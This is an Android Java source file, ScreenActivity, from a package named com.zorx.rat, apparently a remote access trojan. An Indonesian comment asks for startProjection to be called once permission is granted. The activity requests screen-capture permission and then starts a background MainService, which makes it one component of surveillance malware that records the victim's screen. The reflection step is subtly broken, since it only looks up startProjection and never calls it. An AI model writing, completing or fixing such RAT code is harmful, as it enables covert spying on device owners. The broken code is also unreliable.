// File: target/src/com/zorx/rat/ScreenActivity.java
// Overwrite total — panggil startProjection setelah izin granted
package com.zorx.rat;

import android.app.Activity;
import android.content.Intent;
import android.media.projection.MediaProjectionManager;
import android.os.Bundle;

public class ScreenActivity extends Activity {
    @Override protected void onCreate(Bundle b) {
        super.onCreate(b);
        MediaProjectionManager mpm = getSystemService(MediaProjectionManager.class);
        startActivityForResult(mpm.createScreenCaptureIntent(), 1);
    }

    @Override protected void onActivityResult(int rc, int res, Intent data) {
        if (rc == 1 && res == RESULT_OK && data != null) {
            Intent svc = new Intent(this, MainService.class);
            startService(svc);
            try {
                MainService.class.getMethod("startProjection", int.class, Intent.class);
            } catch (Exception e) {}
        }
        finish();
    }
}
